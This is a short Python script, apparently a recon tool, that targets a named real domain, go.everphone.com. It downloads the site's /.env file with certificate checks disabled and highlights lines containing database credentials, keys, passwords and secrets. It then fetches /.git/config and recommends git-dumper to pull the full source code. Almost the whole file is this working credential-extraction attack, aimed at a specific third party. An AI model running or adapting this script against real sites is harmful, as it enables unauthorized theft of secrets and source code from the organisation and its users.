import requests
from colorama import Fore, Style, init
from urllib3.exceptions import InsecureRequestWarning

# --- SETUP ---
init(autoreset=True)
requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

TARGET_DOMAIN = "go.everphone.com"

def validate_leak():
    print(Fore.RED + Style.BRIGHT + f"""
    =======================================================
       CRITICAL LEAK VALIDATOR & EXTRACTOR
       Target: {TARGET_DOMAIN}
    =======================================================
    """)

    # 1. EXTRACT .ENV FILE
    print(Fore.YELLOW + "[*] Attempting to download .env file contents...")
    env_url = f"https://{TARGET_DOMAIN}/.env"
    
    try:
        resp = requests.get(env_url, verify=False, timeout=10)
        
        if resp.status_code == 200:
            content = resp.text
            # False positive check: HTML nahi hona chahiye
            if "<html" in content.lower() or "<body" in content.lower():
                print(Fore.BLUE + "[-] False Positive: Server returned HTML (Error Page).")
            else:
                print(Fore.GREEN + Style.BRIGHT + "[+] SUCCESS! .env File Content Retrieved:\n")
                print(Fore.WHITE + "-" * 50)
                # Sensitive lines filter
                lines = content.split('\n')
                for line in lines:
                    if "DB_" in line or "KEY" in line or "PASS" in line or "SECRET" in line:
                        print(Fore.RED + line) # Highlight passwords
                    else:
                        print(Fore.CYAN + line)
                print(Fore.WHITE + "-" * 50)
        else:
            print(Fore.RED + f"[-] Failed to fetch .env (Status: {resp.status_code})")

    except Exception as e:
        print(Fore.RED + f"[-] Error: {e}")

    # 2. EXTRACT GIT CONFIG
    print(Fore.YELLOW + "\n[*] Attempting to fetch Git Configuration...")
    git_url = f"https://{TARGET_DOMAIN}/.git/config"
    
    try:
        resp = requests.get(git_url, verify=False, timeout=10)
        
        if resp.status_code == 200 and "[core]" in resp.text:
            print(Fore.GREEN + Style.BRIGHT + "[+] SUCCESS! Git Config Found:\n")
            print(Fore.WHITE + resp.text)
            
            if "github.com" in resp.text or "gitlab.com" in resp.text:
                print(Fore.GREEN + "\n[Tip] You can use 'git-dumper' tools to download the entire source code using this info.")
        else:
            print(Fore.BLUE + "[-] .git/config not directly readable (or False Positive).")

    except Exception as e:
        print(Fore.RED + f"[-] Error: {e}")

if __name__ == "__main__":
    validate_leak()
